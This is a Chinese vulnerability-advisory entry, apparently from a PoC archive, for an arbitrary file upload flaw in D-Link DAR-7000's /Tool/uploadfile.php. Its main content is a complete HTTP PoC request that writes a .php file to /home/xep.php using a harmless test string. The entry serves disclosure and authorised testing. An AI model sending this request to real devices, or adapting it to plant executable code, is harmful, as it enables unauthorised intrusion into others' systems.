---
title: D-Link DAR-7000 /Tool/uploadfile.php 任意文件上传漏洞
cve: ''
severity: 高危
type: 文件上传
vendor: d-link
product: D-Link
published: '2023-09-25'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/331a26a6-a759-4f38-885d-8fd8cbbe8498
biupoc_url: https://poc.biu.life/ti/SLardJGuylrKvz6txXWAo87gzH1LNCTeDfXuGv2KAoMBvxbUxTWRXF09IYtNXiHSR7-IL6An-KphftKVYnGRnpP3MAEwrZ8xwlZU_e7FsAbzbU2ZVW1dFg
references: []
---

# D-Link DAR-7000 /Tool/uploadfile.php 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SLardJGuylrKvz6txXWAo87gzH1LNCTeDfXuGv2KAoMBvxbUxTWRXF09IYtNXiHSR7-IL6An-KphftKVYnGRnpP3MAEwrZ8xwlZU_e7FsAbzbU2ZVW1dFg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传
- **影响产品**：D-Link
- **收录日期**：2023-09-25
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /Tool/uploadfile.php HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: keep-alive
Content-Length: 304
Content-Type: multipart/form-data; boundary=f44491ed37caac710dc735c0f62916b9
Cookie: PHPSESSID=fd847fe4280e50c2c3855ffdee69b8f8
Origin: http://[REDACTED]
Referer: http://[REDACTED]/Tool/uploadfile.php
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/117.0

--f44491ed37caac710dc735c0f62916b9
Content-Disposition: form-data; name="file_upload"; filename="contents.php"
Content-Type: application/octet-stream

testxep
--f44491ed37caac710dc735c0f62916b9
Content-Disposition: form-data; name="txt_path"

/home/xep.php
--f44491ed37caac710dc735c0f62916b9--
```

独立文件：[`pocs/2023/2023_d-link-dar-7000-tool-uploadfile-php-任意文件上传漏洞.http`](../../pocs/2023/2023_d-link-dar-7000-tool-uploadfile-php-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/331a26a6-a759-4f38-885d-8fd8cbbe8498
- 无
